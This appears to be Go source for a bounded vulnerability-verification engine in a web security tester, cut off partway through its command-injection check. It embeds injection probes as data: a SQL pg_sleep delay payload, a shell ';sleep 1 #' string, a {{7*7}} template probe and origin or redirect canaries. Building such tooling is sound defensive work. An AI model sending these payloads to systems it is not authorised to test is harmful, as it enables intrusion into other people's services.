package sec

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"html"
	"mime/multipart"
	"net"
	"net/http"
	"net/url"
	"os"
	"sort"
	"strconv"
	"strings"
	"time"
)

// Proof: the effect that was seen is the evidence. A finding is confirmed when
// a request produced an effect that a control request did not, and the record
// says exactly what was sent so a person can run it again by hand.

// Outcomes a proof can end in. "ran_out" and "inconclusive" are different from
// "no_effect": the first two mean the tool could not tell, the last means the
// target answered and nothing happened.
const (
	OutcomeConfirmed    = "confirmed"
	OutcomeLikely       = "likely"
	OutcomeNoEffect     = "no_effect"
	OutcomeInconclusive = "inconclusive"
	OutcomeRanOut       = "ran_out"
	OutcomeRefused      = "refused"
	// OutcomeObserved is a measurement, not a finding: the headers a page sent
	// and the certificate it presented. It never stores anything.
	OutcomeObserved = "observed"
	// OutcomeNotObserved is what a campaign records when it meets a known
	// finding again and the effect is not there this time. It is not a verdict:
	// one proof that sees nothing does not decide that a target was fixed, and
	// the retest is what classifies it.
	OutcomeNotObserved = "not observed"
)

// ProofBudget is how many requests one proof may spend. It is a hard number:
// a class that needs more is split into two plan steps.
const ProofBudget = 3

// BudgetFor is how many requests a class may spend. A delay proof needs two
// control samples and two payload samples, because a difference smaller than
// the control's own spread is not a difference. Every other class fits in 3.
func BudgetFor(class string) int {
	switch class {
	case ProofBOLA:
		// The asking session, an anonymous control, and the bogus id.
		return 4
	case ProofDifferential:
		// One baseline plus two requests per context, and the class stops at the
		// first context that differentiates. A page that never differentiates
		// costs the whole set; that is counted, and the day cap refuses before
		// the run can go past it. Two more are kept for the stability check,
		// which is only spent on the path that is about to claim a finding.
		return 3 + 2*len(injectionContexts)
	case ProofTime:
		// Three control samples and three payload samples: a timing claim that is
		// not repeated on both sides is a measurement of the network, not of the
		// target.
		return 6
	case ProofEnum:
		// The identity known to exist, two made-up identities of the same shape,
		// and a repeat of the known one before any claim is made. The repeat is
		// the difference between "this page tells accounts apart" and "this page
		// mints a token per request".
		return 4
	case ProofCMDI, ProofStoredXSS, ProofMassAssign:
		// A write needs a control read before it, the write itself, and two
		// reads after it.
		return 4
	}
	return ProofBudget
}

// ProofRequest is what was sent, in enough detail to send it again.
type ProofRequest struct {
	Method  string            `json:"method"`
	URL     string            `json:"url"`
	Headers map[string]string `json:"headers,omitempty"`
	// Note says what makes this request the one it is (the payload, the value).
	Note string `json:"note,omitempty"`
}

// ProofResponse is what came back, in enough detail to compare it.
type ProofResponse struct {
	Status  int    `json:"status"`
	Length  int    `json:"length"`
	Hash    string `json:"hash"`
	Excerpt string `json:"excerpt,omitempty"`
	Millis  int64  `json:"millis"`
	// Headers is what a redirect or CORS proof actually read. It is the
	// evidence, so it travels with the record instead of living in a log line.
	Headers map[string]string `json:"headers,omitempty"`
	// Redirects is how many hops the client followed to get here. A target that
	// started sending the browser elsewhere answers 200 at the end of the chain,
	// so without this number a retest cannot tell "same page" from "moved".
	Redirects int `json:"redirects,omitempty"`
}

// ProofSample is one timing or status sample, so a delay proof shows all four
// numbers instead of a conclusion.
type ProofSample struct {
	Kind   string `json:"kind"`
	URL    string `json:"url"`
	Status int    `json:"status"`
	Millis int64  `json:"millis"`
}

// ProofRecord is the evidence for one finding. Every field is required: a
// record with a hole in it is a claim, not evidence.
type ProofRecord struct {
	Class      string        `json:"class"`
	Outcome    string        `json:"outcome"`
	Request    ProofRequest  `json:"request"`
	Response   ProofResponse `json:"response"`
	Control    ProofRequest  `json:"control"`
	ControlRes ProofResponse `json:"control_response"`
	// Observed is the effect in one sentence, in the operator's language.
	Observed string `json:"observed"`
	// Timing is the delta against the control when the class is time based.
	Timing string `json:"timing,omitempty"`
	// CanaryPath is set when this run planted a canary file on the target for a
	// traversal read. The report has to be able to say the tool wrote to the
	// target, and this is the record that says it.
	CanaryPath string `json:"canary_path,omitempty"`
	// Listener is set for out-of-band proofs only.
	Listener string `json:"listener,omitempty"`
	// BudgetUsed is how many of ProofBudget requests went out.
	BudgetUsed int `json:"budget_used"`
	// Reversible is the declaration that the proof did not change the target,
	// with the reason. A write class must say what it changed.
	Reversible    bool   `json:"reversible"`
	ReversibleWhy string `json:"reversible_why"`
	// Replay is a command a person can paste to send the same request again.
	Replay string `json:"replay"`
	// At is when the proof ran, in UTC.
	At string `json:"at"`
	// AuditSeq ties the record to the tamper-evident log.
	AuditSeq int64 `json:"audit_seq,omitempty"`
	// AuditSeqs is one sequence number per request that was sent. The promise
	// is that every request is in the log, so the record has to point at all of
	// them, not at the envelope.
	AuditSeqs []int64 `json:"audit_seqs,omitempty"`
	// Samples are the raw measurements a timing proof compared.
	Samples []ProofSample `json:"samples,omitempty"`
	// Measured is what a measurement class saw, in plain sentences.
	Measured []string `json:"measured,omitempty"`
	// Contexts is every injection context the class tried, in order, and
	// Context is the one that differentiated. A run that tried five and hit none
	// says so: "no effect" alone reads as "tested and clean".
	Contexts []string `json:"contexts,omitempty"`
	Context  string   `json:"context,omitempty"`
	// IDFieldUsed is the field that tied the record to the path, and Inferred is
	// true when the tool found it rather than being told: a reader has to be
	// able to tell an inference from an instruction.
	IDFieldUsed string `json:"id_field_used,omitempty"`
	Inferred    bool   `json:"inferred,omitempty"`
}

// ProofTarget is what a proof is pointed at: one parameter of one URL.
type ProofTarget struct {
	URL   string
	Param string
	// Value is the original value of the parameter, used as the control.
	Value string
	// SessionA and SessionB are files holding a Cookie header, for the authz
	// class. They are read here and never copied into the record: the record
	// keeps a short hash so a person can tell which session was which.
	SessionA string
	SessionB string
	// Payload is the class's own payload when the class is not a fixed one:
	// the traversal path a read proof sends.
	Payload string
	// Canary is the token that was planted in the file, so a read can be told
	// apart from a page that echoes the path back.
	Canary string
	// IDField names the field that carries the object's id, when the body does
	// not echo the path. Naming it turns "this tool cannot tie the record to the
	// id" into a check: that field's value has to equal the path segment.
	IDField string
	// FileExt names the extension an upload proof gives its file. Plenty of apps
	// accept one type and silently drop the rest, so a class that can only post
	// text cannot measure them at all: Juice Shop answers 204 to a .txt and
	// stores nothing. Empty means txt.
	FileExt string
	// BodyJSON makes the write classes send a JSON object instead of a form
	// body. Plenty of APIs answer 500 or 400 to a form and store the JSON, so a
	// class that can only post a form cannot measure them at all.
	BodyJSON bool
}

// Prover runs proofs. Get sends one request; Budget counts them.
type Prover struct {
	Get Getter
	// AuditSeq is the sequence number of the run record for this proof.
	AuditSeq int64
	// budget is the class's request budget, set by Prove.
	budget int
	// slowControl overrides the "the page is already slow" cutoff. It exists so
	// a test can exercise the guard without waiting for a real slow server.
	slowControl int64
	// floorMillis overrides the smallest difference that counts as the delay,
	// so a test can pin the spread rule without sleeping for seconds.
	floorMillis int64
	// OnRequest is called once per request that goes out, with what was sent and
	// what came back. It returns the audit sequence number for that request, so
	// every request has its own line in the log.
	OnRequest func(method, url string, status, bytes int, millis int64, err error) int64
	// DailyLeft is how many requests the engagement may still send today. The
	// cap is checked per request, inside the one place a request can leave, so a
	// run can never push the day past it and then report a number over its own
	// cap.
	DailyLeft int
	// StoppedByDayCap is set when the day's request cap stopped a request
	// before it left. The class sees a failed request; the tool has to know the
	// difference between a target that did not answer and a cap that refused.
	StoppedByDayCap bool
	// Now is the clock a record is stamped with. It is the same clock the rest
	// of the command reads, so a campaign demo that sets the day does not stamp
	// today's date on work done on another one.
	Now func() time.Time
	// Token pins the marker a class would otherwise randomise. A retest sets it
	// to the token the finding was recorded with, so the request it sends is the
	// same request, not a similar one.
	Token string
	// used counts the requests this prover has sent, so the budget is enforced
	// in one place instead of in each class.
	used int
	seqs []int64
}

// Prove runs one class against one target and returns the record.
func (p *Prover) Prove(ctx context.Context, class string, t ProofTarget) (ProofRecord, error) {
	now := time.Now()
	if p.Now != nil {
		now = p.Now()
	}
	rec := ProofRecord{Class: class, At: now.UTC().Format(time.RFC3339), AuditSeq: p.AuditSeq}
	if p.Get == nil {
		return rec, fmt.Errorf("proof: no client")
	}
	if t.URL == "" {
		return rec, fmt.Errorf("proof: needs a url")
	}
	if NeedsParam(class) && t.Param == "" {
		return rec, fmt.Errorf("proof: %s needs a parameter to inject into", class)
	}
	p.budget = BudgetFor(class)
	var out ProofRecord
	var perr error
	switch class {
	case ProofEcho:
		out, perr = p.proveEcho(ctx, t, rec)
	case ProofDifferential:
		out, perr = p.proveDifferential(ctx, t, rec)
	case ProofSSTI:
		out, perr = p.proveSSTI(ctx, t, rec)
	case ProofRedirect:
		out, perr = p.proveRedirect(ctx, t, rec)
	case ProofCORS:
		out, perr = p.proveCORS(ctx, t, rec)
	case ProofCMDI:
		out, perr = p.proveCMDI(ctx, t, rec)
	case ProofAuthz:
		out, perr = p.proveAuthz(ctx, t, rec)
	case ProofBOLA:
		out, perr = p.proveBOLA(ctx, t, rec)
	case ProofHeaders:
		out, perr = p.proveHeaders(ctx, t, rec)
	case ProofTime:
		out, perr = p.proveTime(ctx, t, rec)
	case ProofOOB:
		out, perr = p.proveOOB(ctx, t, rec)
	case ProofTraversal:
		out, perr = p.proveRead(ctx, t, rec)
	case ProofGraphQL:
		out, perr = p.proveGraphQL(ctx, t, rec)
	case ProofUpload:
		out, perr = p.proveUpload(ctx, t, rec)
	case ProofEnum:
		out, perr = p.proveEnumeration(ctx, t, rec)
	case ProofSSRF:
		out, perr = p.proveSSRF(ctx, t, rec)
	case ProofXXE:
		out, perr = p.proveXXE(ctx, t, rec)
	case ProofStoredXSS:
		out, perr = p.proveWrite(ctx, t, rec)
	case ProofMassAssign:
		out, perr = p.proveMassAssign(ctx, t, rec)
	default:
		out = rec
		if isRefusedClass(class) {
			text, _ := RefusalFor(class)
			out.Outcome = OutcomeRefused
			return out, fmt.Errorf("%s", text)
		}
		out.Outcome = OutcomeRefused
		return out, fmt.Errorf("proof: class %q is not built yet; it reports unverified rather than guessing", class)
	}
	out.AuditSeqs = append([]int64{}, p.seqs...)
	return out, perr
}

// proveTime is the blind class: it asks whether a delay the payload names shows
// up in the response time and nowhere else. Three samples on each side, medians
// compared, and a claim only when the difference clears both the target's own
// jitter and a floor a person would notice. A timing claim made on one sample is
// a claim about the network.
func (p *Prover) proveTime(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	payload := strings.TrimSpace(t.Payload)
	if payload == "" {
		rec.Outcome = OutcomeRefused
		return rec, fmt.Errorf("proof: proof.time needs the delay payload to send (--payload), for example 1'||(SELECT 1 FROM pg_sleep(2))||'")
	}
	controlURL, err := baselineURL(t)
	if err != nil {
		rec.Outcome = OutcomeRefused
		return rec, err
	}
	payloadURL := withParam(t.URL, t.Param, payload)
	rec.Request = ProofRequest{Method: "GET", URL: payloadURL, Note: "delay payload in " + t.Param}
	rec.Control = ProofRequest{Method: "GET", URL: controlURL, Note: "control, the parameter own value"}
	rec.Replay = "curl -sS -w '%{time_total}\n' " + shQuote(payloadURL)

	var controlMs, payloadMs []int64
	for i := 0; i < 3; i++ {
		res, cerr := p.get(ctx, controlURL)
		if cerr != nil {
			rec.Outcome = OutcomeInconclusive
			rec.Observed = "the control request failed: " + cerr.Error()
			return rec, nil
		}
		rec.BudgetUsed++
		controlMs = append(controlMs, res.Millis)
		rec.Samples = append(rec.Samples, ProofSample{Kind: "control", URL: controlURL, Status: res.Status, Millis: res.Millis})
	}
	for i := 0; i < 3; i++ {
		res, cerr := p.get(ctx, payloadURL)
		if cerr != nil {
			rec.Outcome = OutcomeInconclusive
			rec.Observed = "the payload request failed: " + cerr.Error()
			return rec, nil
		}
		rec.BudgetUsed++
		payloadMs = append(payloadMs, res.Millis)
		rec.Samples = append(rec.Samples, ProofSample{Kind: "payload", URL: payloadURL, Status: res.Status, Millis: res.Millis})
		rec.Response = proofResponse(res)
	}
	cm, pm := median(controlMs), median(payloadMs)
	delta := pm - cm
	jitter := spread(controlMs)
	floor := int64(300)
	if jitter*3 > floor {
		floor = jitter * 3
	}
	rec.Measured = append(rec.Measured,
		fmt.Sprintf("control median %dms (samples %v)", cm, controlMs),
		fmt.Sprintf("payload median %dms (samples %v)", pm, payloadMs),
		fmt.Sprintf("difference %dms, control spread %dms, floor %dms", delta, jitter, floor))
	switch {
	case delta >= floor:
		rec.Outcome = OutcomeConfirmed
		rec.Observed = fmt.Sprintf("the delay payload took %dms longer than the control on the median of three samples each (%dms against %dms), and the control own spread was %dms", delta, pm, cm, jitter)
	case delta > 0 && delta*2 >= floor:
		rec.Outcome = OutcomeLikely
		rec.Observed = fmt.Sprintf("the payload was %dms slower than the control, which is inside the noise floor of %dms, so this is not proven", delta, floor)
	default:
		rec.Outcome = OutcomeNoEffect
		rec.Observed = fmt.Sprintf("the payload answered in %dms against the control %dms: the delay did not show, so the parameter is not time-injectable", pm, cm)
	}
	rec.Reversible, rec.ReversibleWhy = true, "only GETs were sent; nothing was written"
	return rec, nil
}

// proveOOB is the out-of-band class: it hands the target a URL only our listener
// can answer and asks whether the target called it. A hit carries the token, so
// the callback cannot be a cached page or a guess.
func (p *Prover) proveOOB(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		rec.Outcome = OutcomeRefused
		return rec, fmt.Errorf("proof: proof.oob could not open its listener: %v", err)
	}
	defer ln.Close()
	token := p.marker()
	hits := make(chan string, 4)
	srv := &http.Server{Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		select {
		case hits <- r.URL.Path:
		default:
		}
		w.WriteHeader(200)
	})}
	go func() { _ = srv.Serve(ln) }()
	defer srv.Close()
	callback := "http://" + ln.Addr().String() + "/" + token
	payload := strings.TrimSpace(t.Payload)
	if payload == "" {
		payload = callback
	}
	payload = strings.ReplaceAll(payload, "{callback}", callback)
	payloadURL := withParam(t.URL, t.Param, payload)
	rec.Listener = ln.Addr().String()
	rec.Request = ProofRequest{Method: "GET", URL: payloadURL, Note: "callback " + callback + " in " + t.Param}
	rec.Replay = "curl -sS " + shQuote(payloadURL) + "  # with a listener on " + ln.Addr().String()
	res, cerr := p.get(ctx, payloadURL)
	if cerr != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the request that should have caused the callback failed: " + cerr.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Response = proofResponse(res)
	select {
	case path := <-hits:
		if strings.Contains(path, token) {
			rec.Outcome = OutcomeConfirmed
			rec.Observed = fmt.Sprintf("the target called our listener at %s with the token in the path, so it fetched a URL the parameter named", ln.Addr().String())
			rec.Reversible, rec.ReversibleWhy = true, "only one GET was sent; nothing was written"
			return rec, nil
		}
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the listener was hit, but not with our token: " + path
	case <-time.After(4 * time.Second):
		rec.Outcome = OutcomeNoEffect
		rec.Observed = "no callback arrived within four seconds, so the target did not fetch the URL the parameter named"
	}
	rec.Reversible, rec.ReversibleWhy = true, "only one GET was sent; nothing was written"
	return rec, nil
}

// median and spread are the two numbers a timing claim needs: where the middle
// is, and how far the samples sit from it.
func median(v []int64) int64 {
	if len(v) == 0 {
		return 0
	}
	c := append([]int64{}, v...)
	sort.Slice(c, func(i, j int) bool { return c[i] < c[j] })
	return c[len(c)/2]
}

func spread(v []int64) int64 {
	if len(v) < 2 {
		return 0
	}
	m := median(v)
	dev := make([]int64, 0, len(v))
	for _, x := range v {
		d := x - m
		if d < 0 {
			d = -d
		}
		dev = append(dev, d)
	}
	return median(dev)
}

// NeedsParam says whether a class injects into a query parameter. A CORS check
// asks the site one question about an origin, so asking the operator for a
// parameter it will never use is friction with no safety in it.
func NeedsParam(class string) bool {
	switch class {
	case ProofCORS, ProofAuthz, ProofBOLA, ProofHeaders, ProofUpload, ProofXXE:
		return false
	}
	return true
}

// WritesBody says whether a class sends the parameter in a request body rather
// than in the query string. A body parameter discovered from a document or a
// JSON endpoint can only be tried by these classes: a GET-only class pointed at
// a body field would send the field name in a query string the endpoint does not
// read, and the run would look like a test that found nothing.
func WritesBody(class string) bool {
	switch class {
	case ProofStoredXSS, ProofMassAssign, ProofCMDI, ProofXXE:
		return true
	}
	return false
}

// proveSSTI asks the parameter to do arithmetic in a template expression. The
// result and a random token are sent together, so a page that reflects the
// input shows the expression and a page that evaluates it shows the number.
// Neither, or an unstable answer, is not a finding.
func (p *Prover) proveSSTI(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	token := p.marker()
	expr := "{{7*7}}"
	payload := expr + token
	want := "49" + token

	controlURL, err := baselineURL(t)
	if err != nil {
		rec.Outcome = OutcomeRefused
		return rec, err
	}
	payloadURL := withParam(t.URL, t.Param, payload)

	control, err := p.get(ctx, controlURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Control = ProofRequest{Method: "GET", URL: controlURL, Note: "baseline, the parameter's own value"}
		rec.Observed = "the baseline request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Control = ProofRequest{Method: "GET", URL: controlURL, Note: "baseline, the parameter's own value"}
	rec.ControlRes = proofResponse(control)
	if strings.Contains(control.Body, want) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the baseline already contains the result and the token, so evaluation would prove nothing"
		rec.Reversible, rec.ReversibleWhy = true, "no effect was claimed"
		return rec, nil
	}

	first, err := p.get(ctx, payloadURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Request = ProofRequest{Method: "GET", URL: payloadURL, Note: "expression " + payload}
		rec.Observed = "the payload request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Request = ProofRequest{Method: "GET", URL: payloadURL, Note: "expression " + payload}
	rec.Response = proofResponse(first)
	rec.Replay = "curl -sS " + shQuote(payloadURL)

	if !strings.Contains(first.Body, want) {
		rec.Outcome = OutcomeNoEffect
		switch {
		case strings.Contains(first.Body, payload):
			rec.Observed = "the expression came back exactly as it was sent, so the parameter is reflected and not evaluated"
		case first.Status >= 500:
			rec.Observed = fmt.Sprintf("the server answered %d to the expression, which is an error and not proof of evaluation", first.Status)
		default:
			rec.Observed = "neither the expression nor its result came back, so nothing shows the parameter reaches a template engine"
		}
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}

	// The number appeared next to the token. Send it once more: an evaluation
	// that happens once is not something a report should call confirmed.
	second, err := p.get(ctx, payloadURL)
	rec.BudgetUsed++
	if err != nil {
		rec.Outcome = OutcomeLikely
		rec.Observed = "the expression was evaluated once and the repeat failed: " + err.Error()
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	if !strings.Contains(second.Body, want) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the expression was evaluated once and not on the repeat, so the answer is not stable"
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	rec.Outcome = OutcomeConfirmed
	rec.Observed = fmt.Sprintf("the parameter %s reached a template engine: %s came back as 49 next to our token, twice, and the baseline did not contain it", t.Param, expr)
	rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written and no state changed"
	return rec, nil
}

// canaryHost is a reserved name that never resolves. A redirect proof names it
// so the check can see whether the parameter decides the destination without
// sending a browser, a crawler or a person anywhere.
const canaryHost = "eino-canary.example"

// canaryOrigin is the origin a CORS proof asks the site about.
const canaryOrigin = "https://eino-canary.example"

// redirectRead is what one response says about where the browser would go.
type redirectRead struct {
	Host     string
	Location string
	Why      string
}

// readRedirect resolves the Location against the request, so a relative path
// is read as the page it is instead of being mistaken for our host.
func readRedirect(r HTTPResult, requestURL string) redirectRead {
	loc := strings.TrimSpace(r.Location)
	if loc == "" {
		return redirectRead{Why: fmt.Sprintf("the answer was %d with no Location header, so it is not a redirect", r.Status)}
	}
	base, err := url.Parse(requestURL)
	if err != nil {
		return redirectRead{Location: loc, Why: "the request url does not parse, so the Location cannot be read against it"}
	}
	ref, err := url.Parse(loc)
	if err != nil {
		return redirectRead{Location: loc, Why: "the Location header is not a url: " + loc}
	}
	res := base.ResolveReference(ref)
	host := normalizeHost(res.Host)
	if ref.Host == "" {
		return redirectRead{Host: host, Location: loc,
			Why: fmt.Sprintf("the Location is a relative path (%s), so the browser stays on %s", loc, normalizeHost(base.Host))}
	}
	return redirectRead{Host: host, Location: loc,
		Why: fmt.Sprintf("the Location is %s, which goes to %s, not to our canary", loc, host)}
}

// normalizeHost lowercases a host and drops a trailing dot, so a lookalike is
// compared as itself instead of passing on a spelling difference.
func normalizeHost(h string) string {
	return strings.TrimSuffix(strings.ToLower(strings.TrimSpace(h)), ".")
}

// proveRedirect asks whether the parameter decides where the browser goes.
func (p *Prover) proveRedirect(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	token := p.marker()
	canary := "https://" + canaryHost + "/" + token
	controlURL, err := baselineURL(t)
	if err != nil {
		rec.Outcome = OutcomeRefused
		return rec, err
	}
	payloadURL := withParam(t.URL, t.Param, canary)

	control, err := p.getWith(ctx, controlURL, GetOptions{NoFollow: true})
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Control = ProofRequest{Method: "GET", URL: controlURL, Note: "baseline, the parameter's own value"}
		rec.Observed = "the baseline request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Control = ProofRequest{Method: "GET", URL: controlURL, Note: "baseline, the parameter's own value"}
	rec.ControlRes = proofResponse(control)
	if c := readRedirect(control, controlURL); normalizeHost(c.Host) == canaryHost {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the baseline already redirects to our canary, so the parameter is not what decides it"
		rec.Reversible, rec.ReversibleWhy = true, "no effect was claimed"
		return rec, nil
	}

	first, err := p.getWith(ctx, payloadURL, GetOptions{NoFollow: true})
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Request = ProofRequest{Method: "GET", URL: payloadURL, Note: "target " + canary + " in " + t.Param}
		rec.Observed = "the payload request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Request = ProofRequest{Method: "GET", URL: payloadURL, Note: "target " + canary + " in " + t.Param}
	rec.Response = proofResponse(first)
	rec.Replay = "curl -sSi " + shQuote(payloadURL)

	read := readRedirect(first, payloadURL)
	if read.Host != canaryHost {
		rec.Outcome = OutcomeNoEffect
		rec.Observed = read.Why
		if strings.Contains(read.Host, canaryHost) {
			rec.Observed += " (it only looks like our canary)"
		}
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}

	// It pointed at our canary. Send it once more: a redirect that happens once
	// is not something a report should call confirmed.
	second, err := p.getWith(ctx, payloadURL, GetOptions{NoFollow: true})
	rec.BudgetUsed++
	if err != nil {
		rec.Outcome = OutcomeLikely
		rec.Observed = "the redirect went to our canary once and the repeat failed: " + err.Error()
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	if again := readRedirect(second, payloadURL); again.Host != canaryHost {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the redirect went to our canary once and not on the repeat, so the destination is not decided by the parameter"
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	rec.Outcome = OutcomeConfirmed
	rec.Observed = fmt.Sprintf("the parameter %s decided the Location: %s answered %d and sent the browser to our canary, twice, and the baseline without our value did not", t.Param, read.Location, first.Status)
	rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; the canary is a reserved name that never resolves, so nothing was followed"
	return rec, nil
}

// proveCORS asks whether the site lets our origin read an authenticated answer.
// Both halves are required: an echoed origin with no Allow-Credentials is not a
// finding, because a browser will not attach a cookie to it.
func (p *Prover) proveCORS(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	control, err := p.get(ctx, t.URL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Control = ProofRequest{Method: "GET", URL: t.URL, Note: "baseline, no Origin header"}
		rec.Observed = "the baseline request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Control = ProofRequest{Method: "GET", URL: t.URL, Note: "baseline, no Origin header"}
	rec.ControlRes = proofResponse(control)
	if strings.EqualFold(strings.TrimSpace(control.Headers["Access-Control-Allow-Origin"]), canaryOrigin) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the baseline answer already allows our origin without us asking, so the header proves nothing"
		rec.Reversible, rec.ReversibleWhy = true, "no effect was claimed"
		return rec, nil
	}

	withOrigin := GetOptions{Headers: map[string]string{"Origin": canaryOrigin}}
	first, err := p.getWith(ctx, t.URL, withOrigin)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Request = ProofRequest{Method: "GET", URL: t.URL, Note: "Origin " + canaryOrigin}
		rec.Observed = "the request with our Origin failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Request = ProofRequest{Method: "GET", URL: t.URL, Note: "Origin " + canaryOrigin}
	rec.Response = proofResponse(first)
	rec.Replay = "curl -sSi -H " + shQuote("Origin: "+canaryOrigin) + " " + shQuote(t.URL)

	acao := strings.TrimSpace(first.Headers["Access-Control-Allow-Origin"])
	acac := strings.TrimSpace(first.Headers["Access-Control-Allow-Credentials"])
	switch {
	case acao == "":
		rec.Outcome = OutcomeNoEffect
		rec.Observed = "the answer carried no Access-Control-Allow-Origin, so our origin cannot read it"
	case acao == "*":
		rec.Outcome = OutcomeNoEffect
		rec.Observed = "the answer is a wildcard, and a browser refuses to pair a wildcard with credentials, so no cookie would be sent"
	case !strings.EqualFold(acao, canaryOrigin):
		rec.Outcome = OutcomeNoEffect
		rec.Observed = fmt.Sprintf("the answer allows %q, not our origin", acao)
	case !strings.EqualFold(acac, "true"):
		rec.Outcome = OutcomeNoEffect
		rec.Observed = "our origin is echoed back but Access-Control-Allow-Credentials is not true, so a browser will not send the cookie"
	default:
		rec.Observed = ""
	}
	if rec.Outcome == OutcomeNoEffect {
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}

	second, err := p.getWith(ctx, t.URL, withOrigin)
	rec.BudgetUsed++
	if err != nil {
		rec.Outcome = OutcomeLikely
		rec.Observed = "the answer allowed our origin once and the repeat failed: " + err.Error()
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	acao2 := strings.TrimSpace(second.Headers["Access-Control-Allow-Origin"])
	acac2 := strings.TrimSpace(second.Headers["Access-Control-Allow-Credentials"])
	if !strings.EqualFold(acao2, canaryOrigin) || !strings.EqualFold(acac2, "true") {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "our origin was allowed once and not on the repeat, so the answer is not stable"
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	rec.Outcome = OutcomeConfirmed
	rec.Observed = fmt.Sprintf("the answer allows our origin %s with Access-Control-Allow-Credentials: true, twice, and the same request without an Origin did not", canaryOrigin)
	rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written and no state changed"
	return rec, nil
}

// The delay payload asks for one second of sleep. The proof never trusts the
// number it asked for: it measures the control twice, measures the payload
// twice, and requires the payload to clear the control's own spread.
const (
	cmdiPayload     = ";sleep 1 #"
	cmdiDelayMillis = 1000
	// cmdiSlowControl: a page that already takes longer than this cannot show a
	// one second delay on top of its own latency.
	cmdiSlowControl = 1500
	// cmdiFloorMillis is the smallest difference that counts as the delay, even
	// on a quiet network.
	cmdiFloorMillis = 900
)

func maxMillis(a, b int64) int64 {
	if a > b {
		return a
	}
	return b
}

func minMillis(a, b int64) int64 {
	if a < b {
		return a
	}
	return b
}

func absMillis(a int64) int64 {
	if a < 0 {
		return -a
	}
	return a
}

// proveCMDI measures a one second sleep against the control's own spread.
func (p *Prover) proveCMDI(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	controlURL, err := baselineURL(t)
	if err != nil {
		rec.Outcome = OutcomeRefused
		return rec, err
	}
	payloadURL := withParam(t.URL, t.Param, cmdiPayload)
	rec.Request = ProofRequest{Method: "GET", URL: payloadURL, Note: "delay payload " + cmdiPayload + " in " + t.Param}
	rec.Replay = "curl -sSi " + shQuote(payloadURL)

	c1, err := p.get(ctx, controlURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the first control request failed: " + err.Error()
		return rec, nil
	}
	c2, err := p.get(ctx, controlURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the second control request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed += 2
	rec.Control = ProofRequest{Method: "GET", URL: controlURL, Note: "control, the parameter's own value"}
	rec.ControlRes = proofResponse(c1)
	rec.Samples = append(rec.Samples,
		ProofSample{Kind: "control", URL: controlURL, Status: c1.Status, Millis: c1.Millis},
		ProofSample{Kind: "control", URL: controlURL, Status: c2.Status, Millis: c2.Millis})

	base := maxMillis(c1.Millis, c2.Millis)
	spread := absMillis(c1.Millis - c2.Millis)
	slow := p.slowControl
	if slow <= 0 {
		slow = cmdiSlowControl
	}
	if base > slow {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = fmt.Sprintf("the control already takes %dms, so a one second delay cannot be told apart from the page's own latency", base)
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
		return rec, nil
	}
	required := p.floorMillis
	if required <= 0 {
		required = cmdiFloorMillis
	}
	if floor := 2*spread + 500; floor > required {
		required = floor
	}

	p1, err := p.get(ctx, payloadURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the first payload request failed: " + err.Error()
		return rec, nil
	}
	p2, err := p.get(ctx, payloadURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
